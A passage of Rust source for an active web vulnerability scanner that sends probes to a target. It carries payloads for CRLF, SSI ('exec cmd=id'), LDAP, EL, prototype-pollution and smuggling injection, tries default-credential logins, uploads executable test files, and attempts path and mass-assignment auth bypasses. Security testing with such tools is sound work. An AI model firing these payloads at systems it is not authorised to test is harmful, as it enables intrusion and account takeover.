                url: probe_url.to_string(),
                parameter: Some(ne_key.clone()),
                location: "Query parameter".to_string(),
                evidence: format!(
                    "Possible NoSQL auth bypass: {probe_key}=nonexistent→{bl_status}, {probe_key}[$ne]=nonexistent→{status}"
                ),
                remediation: rule.remediation.clone(),
                references: rule.references.clone(),
            });
            return findings;
        }
    }

    findings
}

async fn check_crlf_inject(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    let sentinel_header = "X-Rulescan-Injected";
    let sentinel_val = "crlf-ok";

    let payloads: &[&str] = &[
        "%0d%0aX-Rulescan-Injected:%20crlf-ok",
        "%0aX-Rulescan-Injected:%20crlf-ok",
        "%0d%0a%09X-Rulescan-Injected:%20crlf-ok",
        "%E5%98%8D%E5%98%8AX-Rulescan-Injected:%20crlf-ok",
        "%u000dX-Rulescan-Injected:%20crlf-ok",
    ];

    let common_params = [
        "url", "redirect", "return", "next", "goto", "dest", "callback", "path", "lang", "locale",
        "ref",
    ];

    let mut cases: Vec<(Url, Vec<(String, String)>, String)> = Vec::new();
    for url in crawled_urls {
        let pairs: Vec<(String, String)> = url
            .query_pairs()
            .map(|(k, v)| (k.into_owned(), v.into_owned()))
            .collect();
        for (k, _) in &pairs {
            cases.push((url.clone(), pairs.clone(), k.clone()));
        }
    }
    for param in &common_params {
        cases.push((base_url.clone(), vec![], (*param).to_string()));
    }
    cases.truncate(15);

    'outer: for (url, orig_pairs, probe_key) in &cases {
        for payload in payloads {
            let probe_url = build_probe_url(url, orig_pairs, probe_key, payload);
            let Ok(resp) = client.get(probe_url.as_str()).send().await else {
                continue;
            };
            for (hname, hval) in resp.headers() {
                if hname.as_str().eq_ignore_ascii_case(sentinel_header) {
                    if hval.to_str().unwrap_or("").contains(sentinel_val) {
                        findings.push(ScanFinding {
                            id: rule.id.clone(),
                            title: rule.title.clone(),
                            severity: rule.severity.clone(),
                            confidence: "high".to_string(),
                            url: probe_url.to_string(),
                            parameter: Some(probe_key.clone()),
                            location: "HTTP response headers".to_string(),
                            evidence: format!(
                                "CRLF injection confirmed: injected header '{sentinel_header}' appeared in response via '{probe_key}={payload}'"
                            ),
                            remediation: rule.remediation.clone(),
                            references: rule.references.clone(),
                        });
                        break 'outer;
                    }
                }
            }
        }
    }

    findings
}

async fn check_host_header_inject(
    client: &Client,
    base_url: &Url,
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    let fake_host = "rulescan-probe.evil.invalid";
    let base = base_url.as_str().trim_end_matches('/');
    let target_urls = [
        base_url.to_string(),
        format!("{base}/reset-password"),
        format!("{base}/forgot-password"),
    ];

    for target_url in &target_urls {
        for host_header in &["Host", "X-Forwarded-Host", "X-Host", "X-Original-Host"] {
            let Ok(resp) = client
                .get(target_url)
                .header(*host_header, fake_host)
                .send()
                .await
            else {
                continue;
            };
            let status = resp.status().as_u16();
            let body = resp.text().await.unwrap_or_default();
            let cap = body.len().min(max_body_bytes);
            let body_str = &body[..cap];
            if body_str.contains(fake_host) {
                let idx = body_str.find(fake_host).unwrap_or(0);
                let start = idx.saturating_sub(30);
                let end = (idx + 100).min(body_str.len());
                findings.push(ScanFinding {
                    id: rule.id.clone(),
                    title: rule.title.clone(),
                    severity: rule.severity.clone(),
                    confidence: "medium".to_string(),
                    url: target_url.to_string(),
                    parameter: Some((*host_header).to_string()),
                    location: "HTTP response body".to_string(),
                    evidence: format!(
                        "{host_header} reflected in body (HTTP {status}): ...{}...",
                        sample(&body_str[start..end], 160)
                    ),
                    remediation: rule.remediation.clone(),
                    references: rule.references.clone(),
                });
                return findings;
            }
        }
    }

    findings
}

async fn check_ssi_inject(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    let ssi_payloads: &[&str] = &[
        "<!--#exec cmd=\"id\"-->",
        "<!--#exec%20cmd=\"id\"-->",
        "<!--#echo var=\"DATE_LOCAL\"-->",
        "<!--#printenv-->",
    ];
    let ssi_sigs: &[&str] = &[
        "uid=",
        "gid=",
        "/bin/bash",
        "/bin/sh",
        "SERVER_SOFTWARE",
        "DOCUMENT_ROOT",
        "document_root",
    ];
    let common_params = ["q", "search", "name", "msg", "input", "text", "comment"];

    let mut cases: Vec<(Url, Vec<(String, String)>, String)> = Vec::new();
    for url in crawled_urls {
        let pairs: Vec<(String, String)> = url
            .query_pairs()
            .map(|(k, v)| (k.into_owned(), v.into_owned()))
            .collect();
        for (k, _) in &pairs {
            cases.push((url.clone(), pairs.clone(), k.clone()));
        }
    }
    for param in &common_params {
        cases.push((base_url.clone(), vec![], (*param).to_string()));
    }
    cases.truncate(15);

    'outer: for (url, orig_pairs, probe_key) in &cases {
        for payload in ssi_payloads {
            let probe_url = build_probe_url(url, orig_pairs, probe_key, payload);
            let Ok(resp) = client.get(probe_url.as_str()).send().await else {
                continue;
            };
            let Ok(bytes) = resp.bytes().await else {
                continue;
            };
            let cap = bytes.len().min(max_body_bytes);
            let body = String::from_utf8_lossy(&bytes[..cap]).to_lowercase();
            for sig in ssi_sigs {
                if body.contains(sig) {
                    let idx = body.find(sig).unwrap_or(0);
                    let start = idx.saturating_sub(20);
                    let end = (idx + 80).min(body.len());
                    findings.push(ScanFinding {
                        id: rule.id.clone(),
                        title: rule.title.clone(),
                        severity: rule.severity.clone(),
                        confidence: "high".to_string(),
                        url: probe_url.to_string(),
                        parameter: Some(probe_key.clone()),
                        location: "Response body".to_string(),
                        evidence: format!(
                            "SSI injection: '{payload}' → '{sig}': ...{}...",
                            sample(&body[start..end], 160)
                        ),
                        remediation: rule.remediation.clone(),
                        references: rule.references.clone(),
                    });
                    break 'outer;
                }
            }
        }
    }

    findings
}

async fn check_ldap_inject(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    let ldap_payloads: &[&str] = &[
        "*",
        "*)(uid=*))(|(uid=*",
        "admin)(&(password=*)",
        "*)(objectClass=*",
    ];
    let ldap_error_sigs: &[&str] = &[
        "ldap_bind",
        "ldap_search",
        "ldaperror",
        "ldap error",
        "invalid dn",
        "invalid filter",
        "bad search filter",
        "javax.naming.namingexception",
        "com.sun.jndi.ldap",
        "org.springframework.ldap",
        "ldap exception",
    ];
    let ldap_params = [
        "user", "username", "email", "cn", "uid", "login", "name", "search", "q",
    ];

    let mut cases: Vec<(Url, Vec<(String, String)>, String)> = Vec::new();
    for url in crawled_urls {
        let pairs: Vec<(String, String)> = url
            .query_pairs()
            .map(|(k, v)| (k.into_owned(), v.into_owned()))
            .collect();
        for (k, _) in &pairs {
            if ldap_params.iter().any(|p| k.to_lowercase().contains(p)) {
                cases.push((url.clone(), pairs.clone(), k.clone()));
            }
        }
    }
    for param in &ldap_params {
        cases.push((base_url.clone(), vec![], (*param).to_string()));
    }
    cases.truncate(15);

    'outer: for (url, orig_pairs, probe_key) in &cases {
        for payload in ldap_payloads {
            let probe_url = build_probe_url(url, orig_pairs, probe_key, payload);
            let Ok(resp) = client.get(probe_url.as_str()).send().await else {
                continue;
            };
            let Ok(bytes) = resp.bytes().await else {
                continue;
            };
            let cap = bytes.len().min(max_body_bytes);
            let body = String::from_utf8_lossy(&bytes[..cap]).to_lowercase();
            for sig in ldap_error_sigs {
                if body.contains(sig) {
                    let idx = body.find(sig).unwrap_or(0);
                    let start = idx.saturating_sub(30);
                    let end = (idx + 120).min(body.len());
                    findings.push(ScanFinding {
                        id: rule.id.clone(),
                        title: rule.title.clone(),
                        severity: rule.severity.clone(),
                        confidence: "medium".to_string(),
                        url: probe_url.to_string(),
                        parameter: Some(probe_key.clone()),
                        location: "Response body".to_string(),
                        evidence: format!(
                            "LDAP error '{sig}' with payload '{payload}': ...{}...",
                            sample(&body[start..end], 160)
                        ),
                        remediation: rule.remediation.clone(),
                        references: rule.references.clone(),
                    });
                    break 'outer;
                }
            }
        }
    }

    findings
}

async fn check_default_creds(
    client: &Client,
    base_url: &Url,
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    let admin_paths = [
        "/admin",
        "/admin/login",
        "/administrator",
        "/administrator/login",
        "/wp-login.php",
        "/wp-admin/",
        "/manager/html",
        "/phpmyadmin/",
        "/login",
        "/signin",
        "/auth/login",
        "/user/login",
        "/console",
        "/dashboard",
        "/panel",
    ];
    let credentials: &[(&str, &str, &str, &str)] = &[
        ("username", "admin", "password", "admin"),
        ("username", "admin", "password", "password"),
        ("username", "admin", "password", "123456"),
        ("username", "admin", "password", "admin123"),
        ("username", "admin", "password", ""),
        ("username", "root", "password", "root"),
        ("username", "test", "password", "test"),
        ("username", "guest", "password", "guest"),
        ("email", "admin@admin.com", "password", "admin"),
    ];
    let success_sigs: &[&str] = &[
        "dashboard",
        "logout",
        "sign out",
        "welcome,",
        "admin panel",
        "control panel",
        "management",
        "overview",
    ];
    let fail_sigs: &[&str] = &["invalid", "incorrect", "failed", "wrong", "error", "denied"];

    for path in &admin_paths {
        let mut url = base_url.clone();
        url.set_path(path);
        url.set_query(None);

        let Ok(get_resp) = client.get(url.as_str()).send().await else {
            continue;
        };
        let get_status = get_resp.status().as_u16();
        if get_status == 404 || get_status == 410 {
            continue;
        }

        let get_body = get_resp.text().await.unwrap_or_default();
        let get_lower = get_body.to_lowercase();
        let has_form = get_lower.contains("<form")
            && (get_lower.contains("password") || get_lower.contains("login"));
        if !has_form && get_status != 200 {
            continue;
        }

        for (user_field, user_val, pass_field, pass_val) in credentials {
            let Ok(resp) = client
                .post(url.as_str())
                .form(&[(*user_field, *user_val), (*pass_field, *pass_val)])
                .send()
                .await
            else {
                continue;
            };

            let status = resp.status().as_u16();
            let final_url = resp.url().to_string();
            let body = resp.text().await.unwrap_or_default();
            let cap = body.len().min(max_body_bytes);
            let body_lower = body[..cap].to_lowercase();

            let looks_success = (status == 302 || status == 301)
                && !final_url.contains("login")
                && !final_url.contains("error");
            let body_success = success_sigs.iter().any(|s| body_lower.contains(s))
                && !fail_sigs.iter().any(|s| body_lower.contains(s));

            if looks_success || body_success {
                findings.push(ScanFinding {
                    id: rule.id.clone(),
                    title: rule.title.clone(),
                    severity: rule.severity.clone(),
                    confidence: "high".to_string(),
                    url: url.to_string(),
                    parameter: Some(format!("{user_field}={user_val}&{pass_field}={pass_val}")),
                    location: path.to_string(),
                    evidence: format!(
                        "Login succeeded with {user_field}='{user_val}' / {pass_field}='{pass_val}' — HTTP {status}, redirected to '{final_url}'"
                    ),
                    remediation: rule.remediation.clone(),
                    references: rule.references.clone(),
                });
                return findings;
            }
        }
    }

    findings
}

async fn check_el_inject(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    let payloads: &[(&str, &str)] = &[
        ("${7*7}", "Spring/JSP EL"),
        ("#{7*7}", "Unified EL / Thymeleaf"),
        ("%24%7b7*7%7d", "URL-encoded Spring EL"),
        ("%{7*7}", "OGNL (Struts2)"),
        ("${T(java.lang.Math).sqrt(49)}", "Spring SpEL T()"),
    ];
    let result_49 = "49";
    let common_params = [
        "q", "search", "name", "input", "text", "value", "msg", "template",
    ];

    let mut cases: Vec<(Url, Vec<(String, String)>, String)> = Vec::new();
    for url in crawled_urls {
        let pairs: Vec<(String, String)> = url
            .query_pairs()
            .map(|(k, v)| (k.into_owned(), v.into_owned()))
            .collect();
        for (k, _) in &pairs {
            cases.push((url.clone(), pairs.clone(), k.clone()));
        }
    }
    for param in &common_params {
        cases.push((base_url.clone(), vec![], (*param).to_string()));
    }
    cases.truncate(20);

    'outer: for (url, orig_pairs, probe_key) in &cases {
        let baseline_url = build_probe_url(url, orig_pairs, probe_key, "el_baseline");
        let Ok(bl) = client.get(baseline_url.as_str()).send().await else {
            continue;
        };
        let bl_body = bl.text().await.unwrap_or_default();
        if bl_body.contains(result_49) {
            continue;
        }

        for (payload, engine) in payloads {
            let probe_url = build_probe_url(url, orig_pairs, probe_key, payload);
            let Ok(resp) = client.get(probe_url.as_str()).send().await else {
                continue;
            };
            let Ok(bytes) = resp.bytes().await else {
                continue;
            };
            let cap = bytes.len().min(max_body_bytes);
            let body = String::from_utf8_lossy(&bytes[..cap]);
            if body.contains(result_49) {
                let idx = body.find(result_49).unwrap_or(0);
                let start = idx.saturating_sub(40);
                let end = (idx + 80).min(body.len());
                findings.push(ScanFinding {
                    id: rule.id.clone(),
                    title: rule.title.clone(),
                    severity: rule.severity.clone(),
                    confidence: "high".to_string(),
                    url: probe_url.to_string(),
                    parameter: Some(probe_key.clone()),
                    location: "Query parameter".to_string(),
                    evidence: format!(
                        "EL injection ({engine}): '{payload}' evaluated to {result_49}: ...{}...",
                        sample(&body[start..end], 160)
                    ),
                    remediation: rule.remediation.clone(),
                    references: rule.references.clone(),
                });
                break 'outer;
            }
        }
    }

    findings
}

async fn check_cors_null_active(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    let mut urls_to_probe: Vec<&Url> = vec![base_url];
    urls_to_probe.extend(crawled_urls.iter().take(10));

    for url in urls_to_probe {
        let Ok(resp) = client
            .get(url.as_str())
            .header("Origin", "null")
            .send()
            .await
        else {
            continue;
        };

        let acao = resp
            .headers()
            .get("access-control-allow-origin")
            .and_then(|v| v.to_str().ok())
            .unwrap_or("")
            .to_lowercase();
        let acac = resp
            .headers()
            .get("access-control-allow-credentials")
            .and_then(|v| v.to_str().ok())
            .unwrap_or("")
            .to_lowercase();

        if acao.trim() == "null" {
            findings.push(ScanFinding {
                id: rule.id.clone(),
                title: rule.title.clone(),
                severity: rule.severity.clone(),
                confidence: "high".to_string(),
                url: url.to_string(),
                parameter: Some("Origin: null".to_string()),
                location: "Access-Control-Allow-Origin header".to_string(),
                evidence: format!(
                    "Server reflects null origin — ACAO: null, ACAC: {acac}. Sandboxed iframes can make credentialed requests."
                ),
                remediation: rule.remediation.clone(),
                references: rule.references.clone(),
            });
            return findings;
        }
    }

    findings
}

async fn check_verb_tamper(
    client: &Client,
    base_url: &Url,
    _crawled_urls: &[Url],
    rule: &Rule,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    let candidate_paths = [
        "/admin",
        "/admin/",
        "/api/admin",
        "/internal",
        "/private",
        "/manage",
        "/config",
        "/settings",
        "/users",
        "/api/users",
    ];
    let tamper_methods = ["HEAD", "OPTIONS", "POST", "PUT", "PATCH", "DELETE", "TRACE"];

    for path in &candidate_paths {
        let mut url = base_url.clone();
        url.set_path(path);
        url.set_query(None);

        let Ok(get_resp) = client.get(url.as_str()).send().await else {
            continue;
        };
        let get_status = get_resp.status().as_u16();
        if get_status != 401 && get_status != 403 {
            continue;
        }

        for method_str in &tamper_methods {
            let Ok(method) = Method::from_bytes(method_str.as_bytes()) else {
                continue;
            };
            let Ok(resp) = client.request(method, url.as_str()).send().await else {
                continue;
            };
            let alt_status = resp.status().as_u16();

            if alt_status == 200 {
                findings.push(ScanFinding {
                    id: rule.id.clone(),
                    title: rule.title.clone(),
                    severity: rule.severity.clone(),
                    confidence: "medium".to_string(),
                    url: url.to_string(),
                    parameter: Some((*method_str).to_string()),
                    location: "HTTP method".to_string(),
                    evidence: format!(
                        "Verb tampering: GET→{get_status} (blocked), {method_str}→{alt_status} (accessible)"
                    ),
                    remediation: rule.remediation.clone(),
                    references: rule.references.clone(),
                });
                return findings;
            }
        }
    }

    findings
}

async fn check_file_upload(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    form_actions: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    let dangerous_exts: &[(&str, &str, &str)] = &[
        (
            "test.php",
            "<?php echo 'rs_upload_test_'.phpversion(); ?>",
            "php",
        ),
        (
            "test.php5",
            "<?php echo 'rs_upload_test_'.phpversion(); ?>",
            "php5",
        ),
        ("test.phtml", "<?php echo 'rs_upload_test_'; ?>", "phtml"),
        (
            "test.asp",
            "<% Response.Write(\"rs_upload_test_\") %>",
            "asp",
        ),
        ("test.jsp", "<%= \"rs_upload_test_\" %>", "jsp"),
        ("test.shtml", "<!--#echo var=\"DOCUMENT_ROOT\"-->", "shtml"),
    ];
    let execution_marker = "rs_upload_test_";

    let known_upload_paths = [
        "/upload",
        "/api/upload",
        "/file/upload",
        "/files/upload",
        "/image/upload",
        "/api/files",
        "/media/upload",
        "/attachments",
    ];
    let mut upload_endpoints: Vec<Url> = Vec::new();
    for url in form_actions {
        let p = url.path().to_lowercase();
        if p.contains("upload") || p.contains("file") || p.contains("media") {
            upload_endpoints.push(url.clone());
        }
    }
    for url in crawled_urls {
        let p = url.path().to_lowercase();
        if p.contains("upload") || p.contains("file") || p.contains("media") {
            upload_endpoints.push(url.clone());
        }
    }
    for path in &known_upload_paths {
        let mut url = base_url.clone();
        url.set_path(path);
        upload_endpoints.push(url);
    }
    upload_endpoints.dedup_by(|a, b| a.path() == b.path());
    upload_endpoints.truncate(8);

    for endpoint in &upload_endpoints {
        for (filename, content, ext) in dangerous_exts {
            let part = reqwest::multipart::Part::bytes(content.as_bytes().to_vec())
                .file_name(*filename)
                .mime_str("application/octet-stream")
                .unwrap_or_else(|_| reqwest::multipart::Part::bytes(content.as_bytes().to_vec()));
            let form = reqwest::multipart::Form::new().part("file", part);

            let Ok(resp) = client.post(endpoint.as_str()).multipart(form).send().await else {
                continue;
            };

            let status = resp.status().as_u16();
            let body = resp.text().await.unwrap_or_default();
            let cap = body.len().min(max_body_bytes);
            let body_str = &body[..cap];

            if status == 200 || status == 201 {
                if body_str.contains(execution_marker) {
                    findings.push(ScanFinding {
                        id: rule.id.clone(),
                        title: rule.title.clone(),
                        severity: "critical".to_string(),
                        confidence: "high".to_string(),
                        url: endpoint.to_string(),
                        parameter: Some(format!("file={filename}")),
                        location: endpoint.path().to_string(),
                        evidence: format!(
                            "CRITICAL: Uploaded {ext} file executed by server — RCE likely. Marker '{execution_marker}' returned in response."
                        ),
                        remediation: rule.remediation.clone(),
                        references: rule.references.clone(),
                    });
                    return findings;
                }
                let url_sigs = ["/upload", "/files/", "/media/", "/static/", ext];
                for sig in &url_sigs {
                    if body_str.contains(sig) {
                        findings.push(ScanFinding {
                            id: rule.id.clone(),
                            title: rule.title.clone(),
                            severity: rule.severity.clone(),
                            confidence: "medium".to_string(),
                            url: endpoint.to_string(),
                            parameter: Some(format!("file={filename}")),
                            location: endpoint.path().to_string(),
                            evidence: format!(
                                "Upload endpoint accepted {ext} file '{filename}' (HTTP {status}). Response suggests file was stored: {}",
                                sample(body_str, 120)
                            ),
                            remediation: rule.remediation.clone(),
                            references: rule.references.clone(),
                        });
                        return findings;
                    }
                }
            }
        }
    }

    findings
}

async fn check_prototype_pollution(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    let pp_payloads: &[(&str, &str)] = &[
        ("__proto__[rulescan_pp]", "pp_marker_value"),
        ("constructor[prototype][rulescan_pp]", "pp_marker_value"),
        ("__proto__.rulescan_pp", "pp_marker_value"),
    ];
    let marker = "pp_marker_value";
    let error_sigs: &[&str] = &[
        "typeerror",
        "cannot set property",
        "cannot read property",
        "object.prototype",
        "__proto__",
        "prototype pollution",
    ];

    let mut urls_to_probe: Vec<&Url> = vec![base_url];
    urls_to_probe.extend(crawled_urls.iter().take(5));

    for url in urls_to_probe {
        for (pp_key, pp_val) in pp_payloads {
            let mut probe = url.clone();
            probe.query_pairs_mut().append_pair(pp_key, pp_val);

            let Ok(resp) = client.get(probe.as_str()).send().await else {
                continue;
            };
            let Ok(bytes) = resp.bytes().await else {
                continue;
            };
            let cap = bytes.len().min(max_body_bytes);
            let body = String::from_utf8_lossy(&bytes[..cap]);
            let body_lower = body.to_lowercase();

            if body.contains(marker) {
                findings.push(ScanFinding {
                    id: rule.id.clone(),
                    title: rule.title.clone(),
                    severity: rule.severity.clone(),
                    confidence: "low".to_string(),
                    url: probe.to_string(),
                    parameter: Some((*pp_key).to_string()),
                    location: "Response body".to_string(),
                    evidence: format!(
                        "Prototype pollution marker reflected: '{pp_key}={pp_val}' appeared in response."
                    ),
                    remediation: rule.remediation.clone(),
                    references: rule.references.clone(),
                });
                return findings;
            }
            for sig in error_sigs {
                if body_lower.contains(sig) {
                    findings.push(ScanFinding {
                        id: rule.id.clone(),
                        title: rule.title.clone(),
                        severity: rule.severity.clone(),
                        confidence: "low".to_string(),
                        url: probe.to_string(),
                        parameter: Some((*pp_key).to_string()),
                        location: "Response body".to_string(),
                        evidence: format!(
                            "Possible prototype pollution: error '{sig}' with '{pp_key}={pp_val}'"
                        ),
                        remediation: rule.remediation.clone(),
                        references: rule.references.clone(),
                    });
                    return findings;
                }
            }
        }
    }

    findings
}

async fn check_http_smuggling(client: &Client, base_url: &Url, rule: &Rule) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    let probe_body = "POST / HTTP/1.1\r\nHost: rulescan-smuggle-probe\r\n\r\nSMUGGLE";

    let Ok(resp) = client
        .post(base_url.as_str())
        .header("Content-Type", "application/x-www-form-urlencoded")
        .header("Content-Length", "0")
        .header("Transfer-Encoding", "chunked")
        .body(format!("0\r\n\r\n{probe_body}"))
        .send()
        .await
    else {
        return findings;
    };

    let status = resp.status().as_u16();
    let body = resp.text().await.unwrap_or_default();

    if body.contains("rulescan-smuggle-probe") {
        findings.push(ScanFinding {
            id: rule.id.clone(),
            title: rule.title.clone(),
            severity: rule.severity.clone(),
            confidence: "medium".to_string(),
            url: base_url.to_string(),
            parameter: Some("Transfer-Encoding / Content-Length".to_string()),
            location: "HTTP/1.1 framing".to_string(),
            evidence: format!(
                "HTTP smuggling: probe host 'rulescan-smuggle-probe' reflected in response (HTTP {status})."
            ),
            remediation: rule.remediation.clone(),
            references: rule.references.clone(),
        });
    }

    findings
}

// ── Path-Based Auth Bypass ────────────────────────────────────────────────

async fn check_path_auth_bypass(
    client: &Client,
    base_url: &Url,
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    // Build raw origin so we can bypass Url normalization
    let raw_origin = {
        let scheme = base_url.scheme();
        let host = base_url.host_str().unwrap_or("localhost");
        let port = base_url.port().map(|p| format!(":{p}")).unwrap_or_default();
        format!("{scheme}://{host}{port}")
    };

    let protected_paths = [
        "/admin",
        "/admin/dashboard",
        "/admin/users",
        "/admin/config",
        "/admin/settings",
        "/api/admin",
        "/api/users",
        "/api/config",
        "/api/settings",
        "/internal",
        "/private",
        "/manage",
        "/management",
        "/control-panel",
        "/panel",
        "/actuator",
        "/actuator/env",
    ];

    // (suffix, description) — appended after the protected path
    let bypass_variants: &[(&str, &str)] = &[
        ("//", "double-slash path segment"),
        ("/./", "dot-segment normalization"),
        ("/;/", "semicolon delimiter (Spring/Tomcat)"),
        ("/..;/", "dot-dot semicolon (Tomcat CVE-2021-41773 style)"),
        ("%2f", "URL-encoded trailing slash"),
        ("%252f", "double-encoded slash"),
        (".json", "extension override: .json"),
        (".html", "extension override: .html"),
        ("%20", "trailing space encoding"),
        ("?", "empty query string"),
        ("#", "fragment identifier"),
        ("/..", "parent directory traversal"),
        ("/", "trailing slash added"),
    ];

    for protected_path in &protected_paths {
        // Step 1: confirm the path is blocked (401 or 403)
        let canonical_url = format!("{raw_origin}{protected_path}");
        let Ok(base_resp) = client.get(&canonical_url).send().await else {
            continue;
        };
        let base_status = base_resp.status().as_u16();
        if base_status != 401 && base_status != 403 {
            continue;
        }

        // Step 2: try suffix bypass variants
        for (variant, desc) in bypass_variants {
            let bypass_url = format!("{raw_origin}{protected_path}{variant}");
            let Ok(resp) = client.get(&bypass_url).send().await else {
                continue;
            };
            let status = resp.status().as_u16();
            if status != 200 {
                continue;
            }
            let body = resp.text().await.unwrap_or_default();
            let cap = body.len().min(max_body_bytes);
            let snippet = &body[..cap];
            // Ignore tiny responses or obvious error pages
            if snippet.len() < 100 || snippet.to_lowercase().contains("not found") {
                continue;
            }

            findings.push(ScanFinding {
                id: rule.id.clone(),
                title: rule.title.clone(),
                severity: rule.severity.clone(),
                confidence: "high".to_string(),
                url: bypass_url.clone(),
                parameter: Some((*desc).to_string()),
                location: format!("{protected_path} → {protected_path}{variant}"),
                evidence: format!(
                    "Auth bypass ({desc}): {protected_path} → {base_status} (blocked), {protected_path}{variant} → 200 ({} bytes)",
                    snippet.len()
                ),
                remediation: rule.remediation.clone(),
                references: rule.references.clone(),
            });
            return findings;
        }

        // Step 3: case-sensitivity bypass (uppercase path)
        let upper_path = protected_path.to_uppercase();
        let upper_url = format!("{raw_origin}{upper_path}");
        if let Ok(resp) = client.get(&upper_url).send().await {
            let status = resp.status().as_u16();
            if status == 200 {
                let body = resp.text().await.unwrap_or_default();
                let cap = body.len().min(max_body_bytes);
                if body[..cap].len() > 100 {
                    findings.push(ScanFinding {
                        id: rule.id.clone(),
                        title: rule.title.clone(),
                        severity: rule.severity.clone(),
                        confidence: "high".to_string(),
                        url: upper_url.clone(),
                        parameter: Some("case-insensitive path".to_string()),
                        location: format!("{protected_path} vs {upper_path}"),
                        evidence: format!(
                            "Case-sensitivity bypass: {protected_path} → {base_status} (blocked), {upper_path} → 200"
                        ),
                        remediation: rule.remediation.clone(),
                        references: rule.references.clone(),
                    });
                    return findings;
                }
            }
        }
    }

    findings
}

// ── Mass Assignment Probe ─────────────────────────────────────────────────

async fn check_mass_assignment(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    form_actions: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    // Marker that should NOT appear in legitimate responses
    let marker = "rulescan_masstest_marker";

    // JSON payload with privilege escalation fields
    let priv_payload = serde_json::json!({
        "role": "admin",
        "roles": ["admin"],
        "isAdmin": true,
        "is_admin": true,
        "admin": true,
        "role_check": marker,
        "permissions": ["*"],
        "privileged": true,
        "group": "admins",
        "access_level": 9999,
        "user_type": "admin",
        "account_type": "superuser",
    });

    // Well-known profile / user-update endpoints
    let profile_paths = [
        "/api/users/me",
        "/api/user",
        "/api/profile",
        "/api/me",
        "/api/account",
        "/api/self",
        "/user/profile",
        "/profile",
        "/account",
        "/api/v1/users/me",
        "/api/v2/users/me",
    ];

    let mut endpoints: Vec<String> = Vec::new();
    // From crawled URLs — API paths
    for url in crawled_urls {
        let p = url.path().to_lowercase();
        if p.starts_with("/api/")
            || p.contains("profile")
            || p.contains("account")
            || p.contains("user")
            || p.contains("setting")
        {
            endpoints.push(url.to_string());
        }
    }
    // Form actions (POST endpoints)
    for url in form_actions {
        endpoints.push(url.to_string());
    }
    // Known paths
    for path in &profile_paths {
        let mut url = base_url.clone();
        url.set_path(path);
        url.set_query(None);
        endpoints.push(url.to_string());
    }
    endpoints.dedup();
    endpoints.truncate(15);

    let payload_str = priv_payload.to_string();

    for endpoint in &endpoints {
        for method in &[Method::PUT, Method::PATCH, Method::POST] {
            let Ok(resp) = client
                .request(method.clone(), endpoint.as_str())
                .header("content-type", "application/json")
                .body(payload_str.clone())
                .send()
                .await
            else {
                continue;
            };

            let status = resp.status().as_u16();
            // Skip hard-fail responses
            if status == 404 || status == 405 || status == 415 {
                continue;
            }

            let body = resp.text().await.unwrap_or_default();
            let cap = body.len().min(max_body_bytes);
            let body_str = &body[..cap];
            let body_lower = body_str.to_lowercase();

            // Marker reflected → server accepted our injected fields
            if body_str.contains(marker) {
                findings.push(ScanFinding {
                    id: rule.id.clone(),
                    title: rule.title.clone(),
                    severity: rule.severity.clone(),
                    confidence: "high".to_string(),
                    url: endpoint.clone(),
                    parameter: Some(format!("{method} /role,isAdmin,admin")),
                    location: "JSON request body".to_string(),
                    evidence: format!(
                        "Mass assignment: marker field 'role_check={marker}' reflected in response — server accepted injected privilege fields (HTTP {status})"
                    ),
                    remediation: rule.remediation.clone(),
                    references: rule.references.clone(),
                });
                return findings;
            }

            // Admin role reflected back in 200 response
            if status == 200
                && (body_lower.contains("\"role\":\"admin\"")
                    || body_lower.contains("\"isadmin\":true")
                    || body_lower.contains("\"is_admin\":true")
                    || body_lower.contains("\"admin\":true"))
            {
                findings.push(ScanFinding {
                    id: rule.id.clone(),
                    title: rule.title.clone(),
                    severity: rule.severity.clone(),
                    confidence: "medium".to_string(),
                    url: endpoint.clone(),
                    parameter: Some(format!("{method} /role,isAdmin")),
                    location: "JSON response body".to_string(),
                    evidence: format!(
                        "Possible mass assignment: {method} with admin role fields → HTTP {status}, response contains privileged role indicator: {}",
                        sample(body_str, 150)
                    ),
                    remediation: rule.remediation.clone(),
                    references: rule.references.clone(),
                });
                return findings;
            }

            // Status escalation: previously 403, now 200 with role payload
            if status == 200 {
                // Check if the same endpoint returns 403/401 without the privilege payload
                let Ok(check_resp) = client
                    .request(method.clone(), endpoint.as_str())
                    .header("content-type", "application/json")
                    .body("{}")
                    .send()
                    .await
                else {
                    continue;
                };
                let check_status = check_resp.status().as_u16();
                if check_status == 403 || check_status == 401 {
                    findings.push(ScanFinding {
                        id: rule.id.clone(),
                        title: rule.title.clone(),
                        severity: rule.severity.clone(),
                        confidence: "medium".to_string(),
                        url: endpoint.clone(),
                        parameter: Some(format!("{method} /role,isAdmin,permissions")),
                        location: "HTTP status differential".to_string(),
                        evidence: format!(
                            "Mass assignment auth bypass: empty body → {check_status}, body with privilege fields (role=admin,isAdmin=true) → {status}"
                        ),
